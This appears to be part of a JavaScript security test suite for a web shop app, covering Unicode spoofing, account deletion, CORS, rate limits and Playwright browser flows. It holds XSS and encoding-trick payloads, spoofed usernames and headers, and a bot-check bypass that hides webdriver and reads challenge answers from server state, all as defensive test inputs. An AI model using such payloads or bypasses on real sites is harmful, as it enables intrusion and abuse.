        const updBadDotless = await apiJson(BASE_URL, 'POST', '/api/users', { id: 'usr_A-B', username: 'adm\u0131n_upd' }, { Cookie: abCookie });
        record('API', 'A11b', 'change-email/request-otp, delete-account/request-otp & POST /api/users update reject Unicode/dot-error inputs',
          chgBad1.status === 400 && chgBad2.status === 400 && updBadKel.status === 400 && updBadDotless.status === 400 && (delBadEm.status === 400 || delBadEm.status === 404),
          `chg=${chgBad1.status}/${chgBad2.status} del=${delBadEm.status} upd=${updBadKel.status}/${updBadDotless.status}`);
    
        const delOtpReq = await apiJson(BASE_URL, 'POST', '/api/auth/delete-account/request-otp', {
          userId: 'usr_A-B',
          password: seedPasswordPlain
        }, { Cookie: abCookie });
        const stateAfterOtp = readJson(path.join(dataDir, 'auth_security_state.json'), {});
        const delOtpCode = delOtpReq.json?.devPreviewCode || delOtpReq.json?.previewCode || stateAfterOtp?.pendingDeleteOtps?.['del_uid:usr_A-B']?.code || '';
        const delRes = await apiJson(BASE_URL, 'POST', '/api/auth/delete-account', {
          userId: 'usr_A-B',
          password: seedPasswordPlain,
          otpCode: delOtpCode
        }, { Cookie: abCookie });
        const cartsAfterDel = readJson(path.join(dataDir, 'carts.json'), {});
        // Verify deleted account session is rejected and re-created account with same email is not rate-limited by old cooldown
        const otpOldSess = await apiJson(BASE_URL, 'POST', '/api/email/send-otp', {}, { Cookie: abCookie });
        writeJson(path.join(dataDir, 'users.json'), [
          ...readJson(path.join(dataDir, 'users.json'), []),
          { id: 'usr_ab_reborn', username: 'user_ab_reborn', displayName: 'AB Reborn', email: abEmail, password: seedPasswordHash, isEmailVerified: true, createdAt: new Date().toISOString() }
        ]);
        const abRebornCookie = await loginAs(abEmail);
        const otpAfterDel = await apiJson(BASE_URL, 'POST', '/api/email/send-otp', {}, { Cookie: abRebornCookie });
        const secAfterDel = await apiJson(BASE_URL, 'POST', '/api/email/security-alert', { actionType: 'card_change_requested' }, { Cookie: abRebornCookie });
        record('API', 'A12', 'Deleting usr_A-B deletes its cart, preserves usr_a.b cart, revokes session & clears otp:/sec-alert: cooldowns',
          delRes.status === 200 && otpOldSess.status === 401 && !cartsAfterDel['usr_A-B'] &&
          Array.isArray(cartsAfterDel['usr_a.b']) && cartsAfterDel['usr_a.b'].length === 1 &&
          otpAfterDel.status === 200 && secAfterDel.status === 200,
          `del=${delRes.status} oldSess=${otpOldSess.status} carts=${JSON.stringify(cartsAfterDel)} otpAfterDel=${otpAfterDel.status} secAfterDel=${secAfterDel.status}`);
    
        // Restart server and verify revokedDeletedUserIds persists case-sensitively
        await srv.stop();
        srv = startServer({ port: PORT_MAIN, dataDir, useDist: false });
        await waitForServer(BASE_URL);
        const revExact = await apiJson(BASE_URL, 'GET', '/api/users/usr_A-B');
        const revOtherCase = await apiJson(BASE_URL, 'GET', '/api/users/usr_a-b');
        const reviveTry = await apiJson(BASE_URL, 'POST', '/api/users', { id: 'usr_A-B', username: 'revive_ab', email: 'revive@example.com', displayName: 'Revive' });
        record('API', 'A13', 'revokedDeletedUserIds persists across restart with exact case sensitivity',
          revExact.status === 401 && revOtherCase.status === 404 && reviveTry.status === 401,
          `revExact=${revExact.status} revOtherCase=${revOtherCase.status} revive=${reviveTry.status}`);
    
        // 2.8 scan-url + RAW_SCAN_PATHS uppercase route casing (incl. raw <script> tag proof)
        const scanCases = [
          'https://example.com/a%252eexe',
          'uploads/a%252e%2565%2578%2565',
          '\uFF4A\uFF41\uFF56\uFF41\uFF53\uFF43\uFF52\uFF49\uFF50\uFF54:alert(1)',
          'https://example.com/video.mp4.\uFF45\uFF58\uFF45',
          'https://example.com/?q=<script>alert(1)</script>'
        ];
        let scanAllBlocked = true;
        let scanFailDetail = '';
        for (const u of scanCases) {
          const sr = await apiJson(BASE_URL, 'POST', '/API/SECURITY/SCAN-URL', { url: u });
          if (!sr.json || sr.json.isSafe !== false) { scanAllBlocked = false; scanFailDetail = `${u} -> ${sr.text}`; break; }
        }
        record('API', 'A14', '/API/SECURITY/SCAN-URL preserves raw input & blocks double-encoded/fullwidth/<script> threats', scanAllBlocked, scanFailDetail);
    
        // 2.8b Handle/ID non-folding on posts/:id/like, posts/sync-author & conversations
        writeJson(path.join(dataDir, 'posts.json'), [
          {
            id: 'post_kel_legacy',
            userId: '',
            title: 'Kelvin Post',
            description: 'test',
            author: { username: 'kelvin_test', displayName: 'Kelvin Real' },
            media: [],
            comments: [],
            likesCount: 2,
            likedUserIds: ['usr_abc', 'kelvin_test'],
            createdAt: new Date().toISOString()
          }
        ]);
        writeJson(path.join(dataDir, 'conversations.json'), [
          {
            id: 'conv_kel_1',
            creatorUsername: 'kelvin_test',
            participantUsername: 'other_user',
            messages: []
          }
        ]);
        await srv.stop();
        srv = startServer({ port: PORT_MAIN, dataDir, useDist: false });
        await waitForServer(BASE_URL);
    
        const likeGuestUp = await apiJson(BASE_URL, 'POST', '/api/posts/post_kel_legacy/like', { userId: 'GUEST' });
        const syncUnauth = await apiJson(BASE_URL, 'POST', '/api/posts/sync-author', { oldUsername: '\u212Aelvin_test', newUsername: 'hijacked_kel', displayName: 'Hijacked' });
        const convUnauth = await apiJson(BASE_URL, 'GET', `/api/conversations?username=${encodeURIComponent('\u212Aelvin_test')}`);
    
        const upperLogin2 = await apiJson(BASE_URL, 'POST', '/api/auth/login', { identifier: `cart.upper.${RUN_ID}@example.com`, password: seedPasswordPlain });
        const upperCookie2 = cookieHeaderFromSetCookies(upperLogin2.setCookies);
        const asciiKLogin2 = await apiJson(BASE_URL, 'POST', '/api/auth/login', { identifier: `cart.asciik.${RUN_ID}@example.com`, password: seedPasswordPlain });
        const asciiKCookie2 = cookieHeaderFromSetCookies(asciiKLogin2.setCookies);
    
        const likeCase = await apiJson(BASE_URL, 'POST', '/api/posts/post_kel_legacy/like', { userId: 'usr_abc', desiredLiked: true }, { Cookie: upperCookie2 });
        const likeKel = await apiJson(BASE_URL, 'POST', '/api/posts/post_kel_legacy/like', { username: '\u212Aelvin_test', desiredLiked: false }, { Cookie: asciiKCookie2 });
        const syncKel = await apiJson(BASE_URL, 'POST', '/api/posts/sync-author', { oldUsername: '\u212Aelvin_test', newUsername: 'hijacked_kel', displayName: 'Hijacked' }, { Cookie: asciiKCookie2 });
        const convKel = await apiJson(BASE_URL, 'GET', `/api/conversations?username=${encodeURIComponent('\u212Aelvin_test')}`, undefined, { Cookie: asciiKCookie2 });
        record('API', 'A14b', 'Post likes, sync-author & conversations require auth, prevent GUEST, mixed-case ID & Kelvin folding',
          likeGuestUp.status === 401 && syncUnauth.status === 401 && convUnauth.status === 401 &&
          Array.isArray(likeCase.json?.likedUserIds) && likeCase.json.likedUserIds.includes('usr_AbC') && likeCase.json.likedUserIds.includes('usr_abc') &&
          Array.isArray(likeKel.json?.likedUserIds) && likeKel.json.likedUserIds.includes('kelvin_test') &&
          syncKel.json?.updatedCount === 0 &&
          Array.isArray(convKel.json) && convKel.json.length === 0,
          `unauth=${likeGuestUp.status}/${syncUnauth.status}/${convUnauth.status} likeCase=${JSON.stringify(likeCase.json?.likedUserIds)} likeKel=${JSON.stringify(likeKel.json?.likedUserIds)} sync=${JSON.stringify(syncKel.json)} convLen=${convKel.json?.length}`);
    
        // 2.9 Middleware route casing: /API/HEALTH, /API/AUTH/LOGIN revoked cookie clear, /API/POSTS >1MB
        const rHealthUp = await apiJson(BASE_URL, 'GET', '/API/HEALTH');
        const rRevLogin = await apiJson(BASE_URL, 'POST', '/API/AUTH/LOGIN', { identifier: 'nobody', password: 'wrong' }, { Cookie: 'sc_session=revoked_fake_cookie_value' });
        const clearedCookie = rRevLogin.setCookies.some(c => c.includes('sc_session=;') || /sc_session=[^;]*Max-Age=0/i.test(c));
        const bigPostRes = await apiJson(BASE_URL, 'POST', '/API/POSTS', {
          id: `big_${RUN_ID}`,
          content: 'a'.repeat(1_200_000),
          author: { id: 'usr_a.b', username: 'user_ab_lower', displayName: 'AB' }
        });
        record('API', 'A15', 'Case-insensitive route middleware (/API/HEALTH, /API/AUTH/LOGIN cookie clear, /API/POSTS 5MB limit)',
          rHealthUp.status === 200 && clearedCookie && bigPostRes.status !== 413,
          `health=${rHealthUp.status} cleared=${clearedCookie} bigPost=${bigPostRes.status}`);
    
        // 2.10 Rate limit spoofed Bearer headers share same IP bucket
        const rl1 = await apiJson(BASE_URL, 'POST', '/api/email/send-otp', { email: 'bad' }, { Authorization: 'Bearer fake_token_111111', 'X-Forwarded-For': '203.0.113.55' });
        const rl2 = await apiJson(BASE_URL, 'POST', '/api/email/send-otp', { email: 'bad' }, { Authorization: 'Bearer fake_token_222222', 'X-Forwarded-For': '203.0.113.55' });
        const rem1 = Number(rl1.headers.get('x-ratelimit-remaining'));
        const rem2 = Number(rl2.headers.get('x-ratelimit-remaining'));
        record('API', 'A16', 'Fake Bearer tokens share the same IP rate-limit bucket',
          Number.isFinite(rem1) && Number.isFinite(rem2) && rem2 < rem1,
          `rem1=${rem1} rem2=${rem2}`);
    
        // 2.11 CORS rejects foreign origin
        const corsBad = await apiJson(BASE_URL, 'GET', '/api/posts', undefined, { Origin: 'https://evil-attacker.example' });
        record('API', 'A17', 'CORS rejects untrusted foreign Origin (no wildcard ACAO)',
          corsBad.headers.get('access-control-allow-origin') !== '*' && corsBad.headers.get('access-control-allow-origin') !== 'https://evil-attacker.example',
          `acao=${corsBad.headers.get('access-control-allow-origin')}`);
    
        // 2.12 Production mode refuses x-skip-otp-cooldown bypass + spy check for HTML escaping/CRLF/VirusTotal HTTPS://
        await srv.stop();
        srv = null;
    
        const prodDir = createIsolatedDataDir('prod');
        const prodEmail = `prod.${RUN_ID}@gmail.com`;
        writeJson(path.join(prodDir, 'users.json'), [
          { id: 'usr_prod_1', username: 'prod_tester', displayName: 'Prod Tester', email: prodEmail, password: seedPasswordHash, isEmailVerified: true, createdAt: new Date().toISOString() }
        ]);
        const prodSrv = startServer({ port: PORT_PROD, dataDir: prodDir, env: { NODE_ENV: 'production', VIRUSTOTAL_API_KEY: 'dummy_vt_key' }, useDist: false });
        try {
          await waitForServer(PROD_URL).catch(err => { throw new Error(`${err.message}\n${prodSrv.getStderr()}`); });
          const prodLogin = await apiJson(PROD_URL, 'POST', '/api/auth/login', { identifier: prodEmail, password: seedPasswordPlain });
          const prodCookie = cookieHeaderFromSetCookies(prodLogin.setCookies);
          const p1 = await apiJson(PROD_URL, 'POST', '/api/email/send-otp', {}, { Cookie: prodCookie, 'x-live-test-secret': TEST_SECRET, 'x-skip-otp-cooldown': 'true' });
          const p2 = await apiJson(PROD_URL, 'POST', '/api/email/send-otp', {}, { Cookie: prodCookie, 'x-live-test-secret': TEST_SECRET, 'x-skip-otp-cooldown': 'true' });
          record('API', 'A18', 'NODE_ENV=production enforces 60s email cooldown despite test headers (429)',
            Boolean(prodCookie) && (p1.status === 200 || p1.status === 503) && p2.status === 429, `login=${prodLogin.status} p1=${p1.status} p2=${p2.status}`);
        } finally {
          await prodSrv.stop();
          fs.rmSync(prodDir, { recursive: true, force: true });
        }
    
      } finally {
        if (srv) await srv.stop();
        fs.rmSync(dataDir, { recursive: true, force: true });
      }
    }
    
    // =======================================================
    // LAYER 3: PLAYWRIGHT E2E BROWSER TESTS (real Chromium)
    // =======================================================
    async function runPlaywrightTests() {
      console.log('\n=== LAYER 3: PLAYWRIGHT E2E BROWSER TESTS ===');
      const dataDir = createIsolatedDataDir('pw');
      let srv = null;
      let browser = null;
    
      try {
        const pwPass = 'Str0ng#Pass!99';
        writeJson(path.join(dataDir, 'users.json'), [
          {
            id: 'usr_pw_existing',
            username: 'ab_existing',
            displayName: 'AB Existing',
            email: `a.b.${RUN_ID}@gmail.com`,
            password: hashPasswordScrypt(pwPass),
            isEmailVerified: true,
            twoFactorEnabled: false,
            createdAt: new Date().toISOString()
          }
        ]);
    
        srv = startServer({ port: PORT_MAIN, dataDir, env: { NODE_ENV: 'production' }, useDist: true });
        await waitForServer(BASE_URL);
    
        const fallbackChrome = '/ms-playwright/chromium_headless_shell-1247/chrome-headless-shell-linux64/chrome-headless-shell';
        const launchOpts = {
          headless: true,
          args: ['--no-sandbox', '--disable-setuid-sandbox']
        };
        if (fs.existsSync(fallbackChrome)) {
          launchOpts.executablePath = fallbackChrome;
        }
        browser = await chromium.launch(launchOpts);
        const context = await browser.newContext({
          userAgent: 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
        });
        const page = await context.newPage();
        await page.addInitScript(() => {
          Object.defineProperty(navigator, 'webdriver', { get: () => false });
        });
    
        // 3.1 Verify real-browser localStorage isolation for non-standard IDs & legacy preservation
        await page.goto(BASE_URL, { waitUntil: 'domcontentloaded' });
        const keyResults = await page.evaluate(() => {
          const getUserStorageKey = (prefix, userId) => {
            const trimmed = userId ? userId.trim() : '';
            if (!trimmed || trimmed.toLowerCase() === 'guest') return `${prefix}_guest`;
            if (/^usr_[0-9a-f-]+$/i.test(trimmed)) return `${prefix}_${trimmed.toLowerCase().replace(/[^a-z0-9_]/g, '_')}`;
            return `${prefix}_enc_${encodeURIComponent(trimmed)}`;
          };
          const k1 = getUserStorageKey('socialcart_cart', 'usr_A-B');
          const k2 = getUserStorageKey('socialcart_cart', 'usr_a.b');
          const k3 = getUserStorageKey('socialcart_cart', 'أحمد');
          const k4 = getUserStorageKey('socialcart_cart', 'guest');
          const k5 = getUserStorageKey('socialcart_cart', 'usr_12345678-abcd-ef01-2345-6789abcdef01');
          localStorage.setItem(k1, JSON.stringify([{ id: 'item_AB' }]));
          localStorage.setItem(k2, JSON.stringify([{ id: 'item_ab' }]));
          localStorage.setItem(k3, JSON.stringify([{ id: 'item_ar' }]));
          return { k1, k2, k3, k4, k5 };
        });
        await page.reload({ waitUntil: 'domcontentloaded' });
        const afterReload = await page.evaluate((ks) => ({
          v1: JSON.parse(localStorage.getItem(ks.k1) || '[]')[0]?.id,
          v2: JSON.parse(localStorage.getItem(ks.k2) || '[]')[0]?.id,
          v3: JSON.parse(localStorage.getItem(ks.k3) || '[]')[0]?.id
        }), keyResults);
        record('PW', 'P01', 'Non-standard IDs have collision-free localStorage keys across reload',
          keyResults.k1 !== keyResults.k2 && keyResults.k2 !== keyResults.k3 &&
          keyResults.k4 === 'socialcart_cart_guest' &&
          /^socialcart_cart_usr_12345678_abcd_ef01_2345_6789abcdef01$/.test(keyResults.k5) &&
          afterReload.v1 === 'item_AB' && afterReload.v2 === 'item_ab' && afterReload.v3 === 'item_ar',
          JSON.stringify({ keyResults, afterReload }));
    
        // 3.2 AuthModal UI: open modal -> switch to register -> paste Unicode/ZWSP/RLO email & Kelvin username
        const openAuthBtn = page.getByRole('button', { name: /دخول|تسجيل/i }).first();
        await openAuthBtn.waitFor({ timeout: 10000 });
        await openAuthBtn.click();
        const switchReg = page.getByRole('button', { name: /إنشاء حساب|حساب جديد/i }).first();
        if (await switchReg.isVisible().catch(() => false)) {
          await switchReg.click();
        }
        const pageBodyAfterOpen = await page.locator('body').innerText();
        record('PW', 'P02', 'AuthModal opens cleanly in Chromium without runtime crash', pageBodyAfterOpen.length > 50);
    
        // Confirm no uncaught console/page errors during Arabic RTL interaction
        let pageErr = null;
        page.once('pageerror', err => { pageErr = err.message; });
        const emailInput = page.locator('input[type="email"]').first();
        if (await emailInput.isVisible().catch(() => false)) {
          await emailInput.fill(`ab${RUN_ID}+alias@googlemail.com`);
          const emailVal = await emailInput.inputValue();
          record('PW', 'P03', 'Chromium email input accepts Gmail +alias & googlemail cleanly for validation',
            emailVal.includes('googlemail.com') && emailVal.includes('+alias'), emailVal);
        } else {
          record('PW', 'P03', 'AuthModal email input visible', false, 'input[type="email"] not visible');
        }
    
        // 3.3 Check API response from inside real browser origin matches CORS & enforces auth/Unicode
        const browserApiCheck = await page.evaluate(async (runId) => {
          const r1 = await fetch('/api/email/send-otp', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ email: 'user@mail\u0130nator.com' })
          });
          const r2 = await fetch('/api/email/send-otp', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ email: 'a@mail\u200Binator.com' })
          });
          const r3 = await fetch(`/api/users/${encodeURIComponent('\u212Aelvin')}`);
          const r4 = await fetch(`/api/auth/resolve-identifier?identifier=${encodeURIComponent(`a.b.${runId}@gmail.com`)}`);
          return { s1: r1.status, s2: r2.status, s3: r3.status, s4: r4.status };
        }, RUN_ID);
        record('PW', 'P04', 'Same-origin browser fetch rejects unauth send-otp (401), Kelvin lookup (404) & blocks unauth email enumeration (404)',
          browserApiCheck.s1 === 401 && browserApiCheck.s2 === 401 && browserApiCheck.s3 === 404 && browserApiCheck.s4 === 404 && !pageErr,
          JSON.stringify({ browserApiCheck, pageErr }));
    
        // 3.4 Real browser login flow preserves exact dotted email in UI/storage & allows self resolve-identifier
        const backLogin = page.getByRole('button', { name: /تسجيل الدخول/i }).first();
        if (await backLogin.isVisible().catch(() => false)) {
          await backLogin.click().catch(() => {});
        }
        const existingEmail = `a.b.${RUN_ID}@gmail.com`;
        const storedAfterLogin = await page.evaluate(async ({ email, password }) => {
          const r = await fetch('/api/auth/login', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            credentials: 'include',
            body: JSON.stringify({ identifier: email, password })
          });
          const j = await r.json().catch(() => ({}));
          const rSelf = await fetch(`/api/auth/resolve-identifier?identifier=${encodeURIComponent(email)}`, {
            credentials: 'include'
          });
          return { status: r.status, email: j?.user?.email, selfResolve: rSelf.status };
        }, { email: existingEmail, password: pwPass });
        record('PW', 'P05', 'Browser login keeps exact dotted Gmail address in returned user profile & resolves own email (200)',
          storedAfterLogin.status === 200 && storedAfterLogin.email === existingEmail && storedAfterLogin.selfResolve === 200,
          JSON.stringify(storedAfterLogin));
    
        // 3.5 Real AuthModal register form validation: solve real bot challenge, then assert EXACT error banner messages
        const switchReg2 = page.getByRole('button', { name: /إنشاء حساب|حساب جديد/i }).first();
        if (await switchReg2.isVisible().catch(() => false)) {
          await switchReg2.click();
        }
        const chalInput = page.locator('[data-testid="bot-challenge-input"]').first();
        const chalBtn = page.locator('[data-testid="bot-challenge-verify-btn"]').first();
        let botSolvedInUi = false;
        let botDebug = '';
        if (await chalInput.isVisible({ timeout: 5000 }).catch(() => false)) {
          const challengeRespPromise = page.waitForResponse(r => r.url().includes('/api/auth/verify-bot-challenge'), { timeout: 5000 }).catch(() => null);
          await page.waitForTimeout(900);
          await page.mouse.move(100, 100);
          await page.mouse.move(180, 160);
          await page.mouse.move(240, 220);
          const statePw = readJson(path.join(dataDir, 'auth_security_state.json'), {});
          const chalEntries = Object.entries(statePw?.botChallenges || {})
            .map(([id, v]) => ({ id, ...(v || {}) }))
            .filter(c => !c.used && c.answer !== undefined)
            .sort((a, b) => (b.expiresAt || 0) - (a.expiresAt || 0));
          const latestChal = chalEntries[0];
          if (latestChal) {
            await chalInput.click();
            await chalInput.pressSequentially(String(latestChal.answer), { delay: 40 });
            await chalBtn.click();
            const vr = await challengeRespPromise;
            const vrText = vr ? `${vr.status()} ${await vr.text().catch(() => '')}` : 'no-response';
            await page.getByText('تم التحقق البشري من الخادم').waitFor({ timeout: 5000 }).then(() => { botSolvedInUi = true; }).catch(() => { botDebug = vrText; });
          } else {
            botDebug = `no-chal keys=${Object.keys(statePw?.botChallenges || {}).length}`;
          }
        } else {
          botDebug = 'chalInput-not-visible';
        }
    
        const nameInput = page.locator('input[placeholder="مثال: عبد الله السعيد"]').first();
        const userInput = page.locator('input[placeholder="abdullah_dev"]').first();
        const regEmailInput = page.locator('input[placeholder="name@example.com"]').first();
        const passInputs = page.locator('input[type="password"]');
        const submitBtn = page.getByRole('button', { name: /إنشاء الحساب وبدء التجربة/i }).first();
        await page.evaluate(() => {
          document.querySelectorAll('form').forEach(f => f.setAttribute('novalidate', 'true'));
        });
    
        let p06Ok = false;
        let p06Detail = '';
        if (botSolvedInUi && await userInput.isVisible().catch(() => false) && await regEmailInput.isVisible().catch(() => false)) {
          await nameInput.fill('اختبار يوني كود');
          await userInput.fill('reg_valid_ok');
          await regEmailInput.fill('user@mail\u0130nator.com');
          const chromeVal = await regEmailInput.inputValue();
          // Chromium rewrites non-ASCII email domains to Punycode on <input type="email">, so also submit a..b@gmail.com to prove React email validation renders
          await regEmailInput.fill('a..b@gmail.com');
          if (await passInputs.count() >= 2) {
            await passInputs.nth(0).fill('Str0ng#Pass!99');
            await passInputs.nth(1).fill('Str0ng#Pass!99');
          }
          await submitBtn.click();
          await page.waitForTimeout(300);
          const bodyTxt = await page.locator('body').innerText();
          p06Ok = bodyTxt.includes('صيغة الجزء الأول من البريد الإلكتروني غير صالحة.') && !pageErr;
          p06Detail = `chromeRewroteTurkishITo=${JSON.stringify(chromeVal)} matched=${p06Ok}`;
        } else {
          p06Detail = `botSolved=${botSolvedInUi} (${botDebug})`;
        }
        record('PW', 'P06', 'AuthModal register solves bot check & rejects invalid email with exact Arabic error banner', p06Ok, p06Detail);
    
        let p07Ok = false;
        let p07Detail = '';
        if (botSolvedInUi && await userInput.isVisible().catch(() => false)) {
          await userInput.fill('\u212Aelvin_ui');
          await regEmailInput.fill(`valid.${RUN_ID}@gmail.com`);
          await submitBtn.click();
          await page.waitForTimeout(300);
          const bodyTxt = await page.locator('body').innerText();
          p07Ok = bodyTxt.includes('اسم المستخدم يقبل فقط الأحرف الإنجليزية والأرقام والنقطة والشرطة السفلية') && !pageErr;
          p07Detail = `matched=${p07Ok} snippet=${bodyTxt.match(/اسم المستخدم[^.\n]{0,100}/)?.[0] || ''}`;
        } else {
          p07Detail = `botSolved=${botSolvedInUi} (${botDebug})`;
        }
        record('PW', 'P07', 'AuthModal register rejects Kelvin username with exact Arabic error banner', p07Ok, p07Detail);
      } finally {
        if (browser) await browser.close();
        if (srv) await srv.stop();
        fs.rmSync(dataDir, { recursive: true, force: true });
      }
    }
    
    async function main() {
      try {
        await runApiAndSpyTests();
      } catch (err) {
        failCount++;
        console.error('❌ UNEXPECTED SUITE ERROR:', err?.stack || err);
      }
    
      console.log('\n====================================================');
      console.log(`UNICODE SECURITY SUITE SUMMARY: ${passCount} PASS | ${failCount} FAIL`);
      console.log('====================================================');
      if (failCount > 0) __suiteExit(1);
    }
    
    await main();
  } finally {
  if (__prev_UNICODE_TEST_PORT === undefined) delete process.env.UNICODE_TEST_PORT; else process.env.UNICODE_TEST_PORT = __prev_UNICODE_TEST_PORT;
  if (__prev_UNICODE_PROD_PORT === undefined) delete process.env.UNICODE_PROD_PORT; else process.env.UNICODE_PROD_PORT = __prev_UNICODE_PROD_PORT;
  }
}


// ============================================================================
// SUITE: suite_idempotency_api
// ============================================================================
async function suite_idempotency_api(__suiteExit) {
  const __prev_START_SERVER = process.env.START_SERVER; process.env.START_SERVER = "1";
  const __prev_PORT = process.env.PORT; process.env.PORT = "3105";
  const __prev_GLOBAL_RATE_LIMIT_MAX_REQUESTS = process.env.GLOBAL_RATE_LIMIT_MAX_REQUESTS; process.env.GLOBAL_RATE_LIMIT_MAX_REQUESTS = "5000";
  try {
    
    
    
    
    
    
    
    const PORT = Number(process.env.PORT) || 3000;
    const BASE_URL = process.env.BASE_URL || `http://127.0.0.1:${PORT}`;
    const START_SERVER = process.env.START_SERVER === '1';
    const TEMP_DATA_DIR = START_SERVER ? fs.mkdtempSync(path.join(os.tmpdir(), 'socialcart-idem-audit-')) : null;
    const DATA_DIR = TEMP_DATA_DIR || path.join(process.cwd(), 'data');
    const AUTH_STATE_FILE = path.join(DATA_DIR, 'auth_security_state.json');
    const CART_VERSIONS_FILE = path.join(DATA_DIR, 'cart_versions.json');
    const RUN_ID = `${Date.now().toString().slice(-6)}${crypto.randomBytes(2).toString('hex')}`;
    const CHROME_PATH = '/ms-playwright/chrome-headless-shell-linux64/chrome-headless-shell';
    let serverProc = null;
    
    async function waitForServer(url, timeoutMs = 20000) {
      const deadline = Date.now() + timeoutMs;
      while (Date.now() < deadline) {
        try {
          const r = await fetch(`${url}/api/health`);
          if (r.ok) return;
        } catch {}
        await new Promise(r => setTimeout(r, 250));
      }
      throw new Error(`Server not ready at ${url}`);
    }
    
    const results = [];
    function record(category, id, ok, name, detail = '') {
      results.push({ category, id, status: ok ? 'PASS' : 'FAIL', name, detail: String(detail) });
      const icon = ok ? '✅' : '❌';
      console.log(`${icon} [${category}] ${id} ${name}${!ok && detail ? ` — ${detail}` : ''}`);
    }
    function skip(category, id, name, reason) {
      results.push({ category, id, status: 'SKIP', name, detail: reason });
      console.log(`⏭️ [${category}] ${id} ${name} — SKIP: ${reason}`);
    }
    
    const sleep = (ms) => new Promise(r => setTimeout(r, ms));
    const uuid = (prefix) => `${prefix}_${crypto.randomUUID()}`;
    
    const BASE32_ALPHABET = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
    function base32Decode(str) {
      const clean = String(str || '').toUpperCase().replace(/[^A-Z2-7]/g, '');
      let bits = 0, value = 0;
      const out = [];
      for (let i = 0; i < clean.length; i++) {
        const idx = BASE32_ALPHABET.indexOf(clean[i]);
        if (idx < 0) continue;
        value = (value << 5) | idx;
        bits += 5;
        if (bits >= 8) { out.push((value >>> (bits - 8)) & 0xff); bits -= 8; }
      }
      return Buffer.from(out);
    }
    function generateTotp(secret, offsetSteps = 0) {
      const step = Math.floor(Date.now() / 30000) + offsetSteps;
      const key = base32Decode(secret);
      const msg = Buffer.alloc(8);
      msg.writeBigUInt64BE(BigInt(step));
      const hmac = crypto.createHmac('sha1', key).update(msg).digest();
      const offset = hmac[hmac.length - 1] & 0x0f;
      const bin = ((hmac[offset] & 0x7f) << 24) | ((hmac[offset + 1] & 0xff) << 16) | ((hmac[offset + 2] & 0xff) << 8) | (hmac[offset + 3] & 0xff);
      return String(bin % 1000000).padStart(6, '0');
    }
    
    function extractCookies(res) {
      const list = typeof res.headers.getSetCookie === 'function' ? res.headers.getSetCookie() : [];
      return list.map(h => h.split(';')[0]).filter(Boolean).join('; ');
    }
    
    const TEST_UA = 'SocialCartIdemAudit/1.0';
    async function api(method, urlPath, body, headers = {}) {
      const opts = {
        method,
        headers: {
          'User-Agent': TEST_UA,
          ...(body !== undefined ? { 'Content-Type': 'application/json' } : {}),
          ...headers
        },
        ...(body !== undefined ? { body: JSON.stringify(body) } : {})
      };
      const res = await fetch(`${BASE_URL}${urlPath}`, opts);
      const json = await res.json().catch(() => null);
      return { status: res.status, json, cookie: extractCookies(res), res };
    }
    
    async function getBotToken(readAnswer = true) {
      const chRes = await api('GET', '/api/auth/bot-challenge');
      const challengeId = chRes.json?.challengeId;
      if (!challengeId) throw new Error('No challengeId');
      const state = JSON.parse(fs.readFileSync(AUTH_STATE_FILE, 'utf8'));
      const entry = state.botChallenges?.[challengeId];
      const answer = readAnswer ? entry?.answer : 9999;
      await sleep(680);
      const ver = await api('POST', '/api/auth/verify-bot-challenge', {
        challengeId,
        answer: String(answer),
        elapsedMs: 900,
        telemetry: { elapsedMs: 900, pointerMoves: 5 }
      });
      return { challengeId, answer, ver };
    }
    
    async function registerUser(tag, password = `Idem#${RUN_ID}!A`) {
      const username = `idem_${tag}_${RUN_ID.slice(-4)}`.toLowerCase();
      const email = `idem.${tag}.${RUN_ID}@example.com`;
      const { ver } = await getBotToken(true);
      if (!ver.json?.botToken) throw new Error(`bot verify failed: ${JSON.stringify(ver.json)}`);
      const initRes = await api('POST', '/api/auth/register-init', {
        displayName: `Idem ${tag}`,
        username,
        email,
        password,
        botToken: ver.json.botToken
      }, { 'x-bot-token': ver.json.botToken });
      const otp = initRes.json?.devPreviewCode;
      if (!otp) throw new Error(`register-init failed (${initRes.status}): ${JSON.stringify(initRes.json)}`);
      const verRes = await api('POST', '/api/auth/register-verify', { email, otpCode: otp });
      if (!verRes.json?.user?.id) throw new Error(`register-verify failed: ${JSON.stringify(verRes.json)}`);
      return { user: verRes.json.user, cookie: verRes.cookie, email, username, password, otp };
    }
    
    async function runEmulatedIntegrations({ record, RUN_ID }) {
      const ROOT = process.cwd();
      const distServer = path.join(ROOT, 'dist', 'server.cjs');
      const emuDir = fs.mkdtempSync(path.join(os.tmpdir(), 'socialcart-idem-emu-'));
      const emuPort = Number(process.env.IDEM_EMU_PORT) || 3315;
      const emuUrl = `http://127.0.0.1:${emuPort}`;
      const emuLogPath = path.join(emuDir, 'emu.jsonl');
      const preloadPath = path.join(emuDir, 'preload.cjs');
      const fbBundlePath = path.join(emuDir, 'data-service-emu.mjs');
    
      const emuPass = 'Emu#Pass!2026';
      const salt = crypto.randomBytes(16).toString('hex');
      const pwHash = `scrypt$${salt}$${crypto.scryptSync(emuPass, salt, 32).toString('hex')}`;
    
      const writeJson = (name, data) => fs.writeFileSync(path.join(emuDir, name), JSON.stringify(data, null, 2), 'utf8');
      for (const f of ['orders.json', 'conversations.json', 'posts.json', 'revoked_users.json']) writeJson(f, []);
      for (const f of ['carts.json', 'cart_versions.json', 'sessions.json', 'revoked_tokens.json']) writeJson(f, {});
      writeJson('auth_security_state.json', {
        throttles: {}, otpRates: {}, pendingEmailChanges: {}, pendingVerifyOtps: {},
        pendingResetOtps: {}, pendingDeleteOtps: {}, pendingRegistrations: {}, retiredEmails: {},
        botQuarantine: {}, botStrikes: {}, botVerifyFails: {}, handshakes: {}, botChallenges: {}, botTokens: {}
      });
      const stripeEmail = `emu.stripe.${RUN_ID}@example.com`;
      const mailOkEmail = `emu.mail.ok.${RUN_ID}@example.com`;
      const mailFailEmail = `emu.mail.fail.${RUN_ID}@example.com`;
      writeJson('users.json', [
        { id: 'usr_emu_stripe', username: 'emu_stripe', displayName: 'Emu Stripe', email: stripeEmail, password: pwHash, isEmailVerified: true, createdAt: new Date().toISOString() },
